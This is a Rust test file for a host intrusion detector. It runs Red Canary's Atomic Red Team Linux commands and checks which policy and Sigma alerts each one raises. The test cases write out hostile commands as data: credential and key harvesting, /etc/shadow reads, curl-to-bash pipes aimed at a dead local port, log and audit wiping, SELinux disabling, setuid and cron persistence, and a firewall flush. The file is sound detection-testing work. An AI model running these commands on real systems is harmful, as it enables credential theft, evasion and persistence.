//! Atomic Red Team tests against the shipped policy and every shipped Sigma
//! pack: which alert each one raises, and which it does not.
//!
//! The commands are Red Canary's (MIT), from
//! `redcanaryco/atomic-red-team` at a0e3f9bc69fed2fd711bd1f1aa87a40c33482fe6,
//! named by the first eight digits of their GUID. They run as written, newlines
//! included, with these changes: hosts are 127.0.0.1:9, where nothing
//! listens, since the rules look at the command and not at the answer;
//! `LinEnum.sh` is an empty script; and a test marked "part" leaves out lines
//! that touch no rule here.

use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;
use std::thread::sleep;
use std::time::{Duration, Instant};

use anyhow::{Context, Result, ensure};
use trueroot_events::{Event, Tag};

use super::Scenario;
use super::lineage::{AGENT, EV, LT_NPM, PATH, command};
use super::loader::{READY, fresh, start_ready};
use super::policy::{POLICY_DIR, remove_dir, rule_id, write};
use super::server_profile::{PACKS, SIGMA_DIR, install_packs};
use super::web::{Server, catalogue, install};
use crate::ctx::Ctx;

pub const SCENARIOS: &[Scenario] = &[Scenario {
    name: "atomic_red_team_linux",
    distros: &["fedora"],
    run: atomic_red_team_linux,
}];

const FENCE: &str = "trueroot.cred.shadow_read_tool";
const LINENUM: &str = "/var/tmp/trueroot-atomic/LinEnum.sh";

/// Who runs the test.
#[derive(Clone, Copy, Debug)]
enum Who {
    Agent,
    Install,
    Web,
}
use Who::{Agent, Install, Web};

impl Who {
    fn tag(self) -> Tag {
        match self {
            Agent => Tag::Agent,
            Install => Tag::PkgInstall,
            Web => Tag::WebSpawn,
        }
    }
}

struct Case {
    /// The test's technique and GUID; `variant` marks one of ours.
    test: &'static str,
    who: Who,
    /// The shell the test names.
    shell: &'static str,
    /// Programs it needs; without them the case is skipped, and says so.
    needs: &'static [&'static str],
    cmd: &'static str,
    cleanup: &'static str,
    /// Rules that must alert.
    want: &'static [&'static str],
    /// Rules a reader would expect here and that stay silent.
    silent: &'static [&'static str],
}

const fn c(test: &'static str, who: Who, cmd: &'static str, want: &'static [&'static str]) -> Case {
    Case {
        test,
        who,
        shell: "sh",
        needs: &[],
        cmd,
        cleanup: "",
        want,
        silent: &[],
    }
}

const BASHRC: &str =
    "echo 'echo \"Hello from Atomic Red Team T1546.004\" > /tmp/T1546.004' >> ~/.bashrc\n";
const USER_UNIT: &str = "mkdir -p $HOME/.config/systemd/user\n\
    echo \"[Unit]\" > $HOME/.config/systemd/user/sysmon.service\n\
    echo \"Description=System Monitor Service\" >> $HOME/.config/systemd/user/sysmon.service\n";
const USER_UNIT_RM: &str = "rm -f $HOME/.config/systemd/user/sysmon.service";
const PIPE: &str = "trueroot.exec.download_pipe_shell";
const LOG_WIPE: &str = "trueroot.evasion.log_wipe";
const TOOL_STOP: &str = "trueroot.evasion.security_tool_stop";
const KEYS: &str = "trueroot.cred.private_key_search";
const SETUID: &str = "trueroot.persist.setuid_shell";

/// The web cases come first: later ones remove the files they read.
const CASES: &[Case] = &[
    c(
        "T1552.001 aa12eb29 find GCP credentials",
        Web,
        r#"find / -path '*/.config/gcloud/credentials.db' -type f -exec sh -c 'echo "=== $1 ===" >> /tmp/creds.txt; cat "$1" >> /tmp/creds.txt' _ {} \; 2>/dev/null
"#,
        &["cred.cloud.web"],
    ),
    c(
        "T1552.001 c8367142 find git credentials",
        Web,
        r#"find / -name '.git-credentials' -type f -exec sh -c 'echo "=== $1 ===" >> /tmp/creds.txt; cat "$1" >> /tmp/creds.txt' _ {} \; 2>/dev/null
"#,
        &["cred.dev-tokens.web"],
    ),
    c(
        "T1552.003 3cfde62b search bash history",
        Web,
        "cat ~/.bash_history | grep -e '-p ' -e 'pass' -e 'ssh' > /tmp/loot.txt\n",
        &["cred.history.web"],
    ),
    c(
        "T1003.008 3723ab77 read /etc/shadow",
        Web,
        "sudo cat /etc/shadow > /tmp/T1003.008.txt\ncat /tmp/T1003.008.txt\n",
        &["cred.system.web", FENCE],
    ),
    c(
        "T1053.003 078e69eb add to /etc/cron.d",
        Web,
        "echo \"echo '*/5     *       *       *       *       root    echo \"Hello from Atomic Red Team\"' > /tmp/atomic.log\" > /etc/cron.d/persistevil\n",
        &["persist.system.web"],
    ),
    Case {
        needs: &["visudo"],
        ..c(
            "T1548.003 a7b17659 unlimited sudo timeout",
            Web,
            "sudo sed -i 's/env_reset.*$/env_reset,timestamp_timeout=-1/' /etc/sudoers\nsudo visudo -c -f /etc/sudoers\n",
            &["persist.privilege.web"],
        )
    },
    c(
        "T1546.004 0a898315 add to .bashrc",
        Web,
        BASHRC,
        &["persist.shell-rc.web"],
    ),
    c(
        "T1546.004 0a898315 add to .bashrc",
        Agent,
        BASHRC,
        &["persist.shell-rc.agent"],
    ),
    c(
        "T1546.004 0a898315 add to .bashrc",
        Install,
        BASHRC,
        &["persist.shell-rc.install"],
    ),
    // `cred.ssh` excludes this file on purpose; `persist.shell-rc` has it.
    c(
        "T1098.004 342cc723 rewrite authorized_keys",
        Agent,
        "if [ -f ~/.ssh/authorized_keys ]; then ssh_authorized_keys=$(cat ~/.ssh/authorized_keys); echo \"$ssh_authorized_keys\" > ~/.ssh/authorized_keys; fi;\n",
        &["persist.shell-rc.agent"],
    ),
    Case {
        shell: "bash",
        cleanup: USER_UNIT_RM,
        ..c(
            "T1543.002 a29738b0 user unit (part)",
            Agent,
            USER_UNIT,
            &["persist.user-units.agent"],
        )
    },
    Case {
        shell: "bash",
        cleanup: USER_UNIT_RM,
        ..c(
            "T1543.002 a29738b0 user unit (part)",
            Install,
            USER_UNIT,
            &["persist.user-units.install"],
        )
    },
    Case {
        needs: &["at"],
        ..c(
            "T1053.002 7266d898 at job",
            Agent,
            r#"echo "echo Hello from Atomic Red Team" | at now + 1 minute"#,
            &["trueroot.agent.at_job"],
        )
    },
    Case {
        needs: &["crontab"],
        cleanup: "crontab -r",
        ..c(
            "T1053.003 435057fb replace crontab",
            Agent,
            "crontab -l > /tmp/notevil\necho \"* * * * * /tmp/evil.sh\" > /tmp/persistevil && crontab /tmp/persistevil\n",
            &["trueroot.agent.crontab_edit"],
        )
    },
    Case {
        cleanup: "systemctl stop Atomic-Red-Team.timer",
        ..c(
            "T1053.006 d3eda496 transient timer",
            Agent,
            "systemd-run --unit=Atomic-Red-Team --on-calendar '*:0/1' /bin/sh -c 'echo \"$(date) $(whoami)\" >>/tmp/log'\n",
            &["trueroot.agent.systemd_run"],
        )
    },
    c(
        "T1569.003 a73a886f transient service",
        Agent,
        "systemd-run --unit=atomic-transient --wait /bin/bash -c \"id > /tmp/atomic_transient_output.txt\"\n",
        &["trueroot.agent.systemd_run"],
    ),
    c(
        "T1552.005 c9aa1ca4 EC2 metadata (part)",
        Agent,
        "token=$(curl -s --connect-timeout 2 -m 5 -X PUT \"http://169.254.169.254/latest/api/token\" -H \"X-aws-ec2-metadata-token-ttl-seconds: 21600\")\n",
        &["trueroot.cred.imds_request"],
    ),
    c(
        "T1059.004 a2b35a63 LinEnum",
        Agent,
        "chmod +x /var/tmp/trueroot-atomic/LinEnum.sh\nbash /var/tmp/trueroot-atomic/LinEnum.sh\n",
        &["trueroot.recon.known_tool"],
    ),
    Case {
        cleanup: "rm -rf /tmp/art-staging",
        ..c(
            "T1552.004 7c247dc7 copy ssh keys",
            Agent,
            "mkdir /tmp/art-staging\nfind / -name id_rsa 2>/dev/null -exec cp --parents {} /tmp/art-staging \\;\nexit 0\n",
            &[KEYS],
        )
    },
    c(
        "T1552.004 5e417277 find TLS keys",
        Agent,
        r#"for file_extension in *.key *.pem *.p12 *.pfx; do find / -name "$file_extension" -type f -exec sh -c 'echo "=== $1 ===" >> /tmp/creds.txt; cat "$1" >> /tmp/creds.txt' _ {} \; 2>/dev/null; done
"#,
        &[KEYS],
    ),
    // The shell is followed by a newline here, by a space below.
    Case {
        needs: &["wget"],
        ..c(
            "T1059.004 d0c88567 pipe to shell",
            Agent,
            "curl -sS http://127.0.0.1:9/echo-art-fish.sh | bash\nwget --quiet -O - http://127.0.0.1:9/echo-art-fish.sh | bash\n",
            &[PIPE],
        )
    },
    c(
        "T1059.004 fca246a8 pipe to shell",
        Agent,
        "cd /tmp\ncurl -s http://127.0.0.1:9/pipe-to-shell.sh |bash\nls -la /tmp/art.txt      \n",
        &[PIPE],
    ),
    c(
        "T1074.001 39ce0303 pipe to shell",
        Agent,
        "curl -s http://127.0.0.1:9/Discovery.sh | sh -s > /tmp/T1074.001_discovery.log\n",
        &[PIPE],
    ),
    // The pair that differs only in the separator.
    c(
        "variant pipe to shell, then `;`",
        Agent,
        "curl -s http://127.0.0.1:9/x | bash; true",
        &[PIPE],
    ),
    c(
        "variant pipe to shell, then a newline",
        Agent,
        "curl -s http://127.0.0.1:9/x | bash\ntrue",
        &[PIPE],
    ),
    // Another program ends the pipe; the shell on the next line does not.
    Case {
        silent: &[PIPE],
        ..c(
            "variant pipe to head, then a shell",
            Agent,
            "curl -s http://127.0.0.1:9/x |head\nbash -c true",
            &[],
        )
    },
    c(
        "T1070.003 47966a1d truncate history",
        Agent,
        "truncate -s0 ~/.bash_history\n",
        &[LOG_WIPE],
    ),
    c(
        "T1070.003 a934276e rm history",
        Agent,
        "rm ~/.bash_history\n",
        &[LOG_WIPE],
    ),
    c(
        "T1070.003 23d348f3 history to /dev/null",
        Agent,
        "ln -sf /dev/null ~/.bash_history\n",
        &[LOG_WIPE],
    ),
    // A redirection: documented in the rule.
    Case {
        silent: &[LOG_WIPE],
        ..c(
            "T1070.003 cbf506a5 echo over history",
            Agent,
            "echo \"\" > ~/.bash_history\n",
            &[],
        )
    },
    c(
        "T1685.006 bd8ccc45 rm logs",
        Agent,
        "rm -rf /var/log/messages\nrm -rf /var/log/security\n",
        &[LOG_WIPE],
    ),
    // The other half of T1685.006 ca50dd85, whose `rm` does match. This one
    // is no attack: 0 is no limit, and journalctl deletes nothing.
    Case {
        silent: &[LOG_WIPE],
        ..c(
            "T1685.006 ca50dd85 journal vacuum (part)",
            Agent,
            "sudo journalctl --vacuum-time=0 #clears the journal while still keeping the journal files in place\n",
            &[],
        )
    },
    c(
        "variant journal vacuum that deletes",
        Agent,
        "sudo journalctl --rotate --vacuum-time=1ms\n",
        &[LOG_WIPE],
    ),
    Case {
        cleanup: "auditctl -e 1",
        ..c(
            "T1685.004 7906f0a6 auditctl -e 0",
            Agent,
            "auditctl -e 0\n",
            &[TOOL_STOP],
        )
    },
    c(
        "T1685.004 33a29ab1 auditctl -D",
        Agent,
        "auditctl -D\n",
        &[TOOL_STOP],
    ),
    Case {
        cleanup: "systemctl start systemd-journald",
        ..c(
            "T1685 c3a377f9 stop journald",
            Agent,
            "sudo systemctl stop systemd-journald #disables journal logging\n",
            &[TOOL_STOP],
        )
    },
    c(
        "T1685 4ce786f8 stop rsyslog",
        Agent,
        "systemctl stop rsyslog ; systemctl disable rsyslog\n",
        &[TOOL_STOP],
    ),
    Case {
        needs: &["setenforce"],
        cleanup: "setenforce 1",
        ..c(
            "T1685 fc225f36 disable SELinux",
            Agent,
            "setenforce 0\n",
            &[TOOL_STOP],
        )
    },
    Case {
        cleanup: "rm -f /tmp/evilBinary",
        ..c(
            "T1548.001 759055b3 setuid",
            Agent,
            "sudo touch /tmp/evilBinary\nsudo chown root /tmp/evilBinary\nsudo chmod u+xs /tmp/evilBinary\n",
            &[SETUID],
        )
    },
    // Left out on purpose: `chmod g+s` on a shared directory is common.
    Case {
        cleanup: "rm -f /tmp/evilBinary",
        silent: &[SETUID],
        ..c(
            "T1548.001 db55f666 setgid",
            Agent,
            "sudo touch /tmp/evilBinary\nsudo chown root /tmp/evilBinary\nsudo chmod g+xs /tmp/evilBinary\n",
            &[],
        )
    },
    // Named "with `root` UID and GID", but it sets the GID only.
    Case {
        cleanup: "userdel butter",
        silent: &["trueroot.persist.uid0_account"],
        ..c(
            "T1136.001 a1040a30 root-group account (part)",
            Agent,
            "useradd -g 0 -M -d /root -s /bin/bash butter\n",
            &["persist.privilege.agent"],
        )
    },
    Case {
        needs: &["iptables"],
        cleanup: "iptables-restore < /tmp/iptables.rules",
        ..c(
            "T1686 7784c64e flush iptables",
            Agent,
            "iptables-save > /tmp/iptables.rules\niptables -F\n",
            &["trueroot.impact.firewall_flush"],
        )
    },
];

fn has_tag(e: &Event, t: Tag) -> bool {
    e.lineage
        .as_ref()
        .and_then(|l| l.tags.as_ref())
        .is_some_and(|v| v.contains(&t))
}

fn is_alert(e: &Event) -> bool {
    matches!(e.event.action.as_str(), "sigma_match" | "policy_match")
}

/// Every alert so far, once the detector is past everything run before this:
/// an untagged `cat /etc/shadow` alerts behind it, on the same queue.
fn alerts(ctx: &Ctx) -> Result<Vec<Event>> {
    let tags = [Tag::Agent, Tag::PkgInstall, Tag::WebSpawn];
    let fences = |v: &[Event]| {
        v.iter()
            .filter(|e| rule_id(e) == Some(FENCE) && !tags.iter().any(|t| has_tag(e, *t)))
            .count()
    };
    let before = fences(&ctx.events_matching(is_alert));
    let st = command(&["cat", "/etc/shadow"]).status()?;
    ensure!(st.success(), "cat /etc/shadow exited {st}");
    let deadline = Instant::now() + EV;
    loop {
        let all = ctx.events_matching(is_alert);
        if fences(&all) > before {
            return Ok(all);
        }
        ensure!(Instant::now() < deadline, "no {FENCE} alert within {EV:?}");
        sleep(Duration::from_millis(50));
    }
}

fn on_path(program: &str) -> bool {
    PATH.split(':').any(|d| Path::new(d).join(program).exists())
}

fn attack(case: &Case, web: &Server) -> Result<()> {
    let (exe, script) = match case.who {
        Web => return web.run(case.cmd).map(drop),
        Agent => (AGENT, "\"$1\" -c \"$2\"; exit $?"),
        // PKG_INSTALL is on the children of `lt-npm`.
        Install => (LT_NPM, "\"$1\" -c \"$2\" & wait $!"),
    };
    // Its exit status is the attack's, which may well fail.
    command(&[exe, "-c", script, "lt", case.shell, case.cmd])
        .status()
        .with_context(|| format!("running {}", case.test))
        .map(drop)
}

/// A file's bytes and mode.
type Contents = (Vec<u8>, u32);

/// Files the attacks change, as they were; `None` was not there.
struct Saved(Vec<(&'static str, Option<Contents>)>);

impl Saved {
    fn take(paths: &[&'static str]) -> Result<Self> {
        let mut v = Vec::new();
        for &p in paths {
            let old = match fs::metadata(p) {
                Ok(m) => Some((fs::read(p)?, m.permissions().mode())),
                Err(_) => None,
            };
            v.push((p, old));
        }
        Ok(Self(v))
    }

    fn restore(self) -> Result<()> {
        for (p, old) in self.0 {
            let _ = fs::remove_file(p);
            if let Some((body, mode)) = old {
                fs::write(p, body).with_context(|| format!("restoring {p}"))?;
                fs::set_permissions(p, fs::Permissions::from_mode(mode))?;
            }
        }
        Ok(())
    }
}

/// Each test of [`CASES`] raises the alerts it lists, under the lineage tag
/// of whoever ran it, and none of the ones listed as silent.
fn atomic_red_team_linux(ctx: &Ctx) -> Result<()> {
    ensure!(
        std::env::var("HOME").as_deref() == Ok("/root"),
        "the tests' `~` must be /root, which the policy guards"
    );
    fresh()?;
    remove_dir(SIGMA_DIR)?;
    remove_dir(POLICY_DIR)?;
    install()?;
    install_packs()?;
    ctx.install_test_catalogue(&catalogue());
    let saved = Saved::take(&[
        "/root/.bashrc",
        "/root/.bash_history",
        "/root/.ssh/authorized_keys",
        "/root/.git-credentials",
        "/root/.config/gcloud/credentials.db",
        "/etc/sudoers",
        "/etc/cron.d/persistevil",
    ])?;
    // Before the daemon starts: a class is resolved at apply.
    fs::create_dir_all("/etc/cron.d")?;
    fs::create_dir_all("/root/.config/systemd/user")?;
    for p in [
        "/root/.bash_history",
        "/root/.ssh/authorized_keys",
        "/root/.git-credentials",
        "/root/.config/gcloud/credentials.db",
    ] {
        if !Path::new(p).exists() {
            write(p, "trueroot vmtest\n")?;
        }
    }
    write(LINENUM, "exit 0\n")?;
    let run = run_cases(ctx);
    let restored = saved.restore();
    remove_dir(SIGMA_DIR)?;
    run.and(restored)
}

fn run_cases(ctx: &Ctx) -> Result<()> {
    let cfg = format!(
        "sigma_rules_dir = \"{SIGMA_DIR}\"\ncoverage_interval_s = 3600\n\
         ecs_rate_bytes_per_s = 1073741824\necs_burst_bytes = 1073741824\n"
    );
    let (_d, _) = start_ready(ctx, &cfg, &[])?;
    let rules = PACKS.iter().filter(|(f, _)| f.ends_with(".yml")).count();
    let deadline = Instant::now() + READY;
    while ctx.status_json()?["pipeline"]["sigma"]["rules_loaded"] != rules {
        ensure!(Instant::now() < deadline, "want {rules} Sigma rules loaded");
        sleep(Duration::from_millis(100));
    }
    let web = Server::start(18477, false)?;

    let mut wrong = Vec::new();
    let mut seen = alerts(ctx)?.len();
    for case in CASES {
        if let Some(p) = case.needs.iter().find(|p| !on_path(p)) {
            println!("  skip {:?} {}: no {p} on this leg", case.who, case.test);
            continue;
        }
        attack(case, &web)?;
        let all = alerts(ctx)?;
        let mut got: Vec<&str> = all[seen..]
            .iter()
            .filter(|e| has_tag(e, case.who.tag()))
            .filter_map(rule_id)
            .collect();
        got.sort_unstable();
        got.dedup();
        let missing: Vec<_> = case.want.iter().filter(|r| !got.contains(r)).collect();
        let closed: Vec<_> = case.silent.iter().filter(|r| got.contains(r)).collect();
        let ok = missing.is_empty() && closed.is_empty();
        let line = format!("{:?} {}: {got:?}", case.who, case.test);
        println!("  {} {line}", if ok { "pass" } else { "FAIL" });
        if !ok {
            wrong.push(format!(
                "{line}; no alert {missing:?}; alert it should not raise {closed:?}"
            ));
        }
        if !case.cleanup.is_empty() {
            command(&["/bin/sh", "-c", case.cleanup]).status()?;
        }
        seen = alerts(ctx)?.len();
    }
    ensure!(wrong.is_empty(), "{}", wrong.join("\n- "));
    Ok(())
}
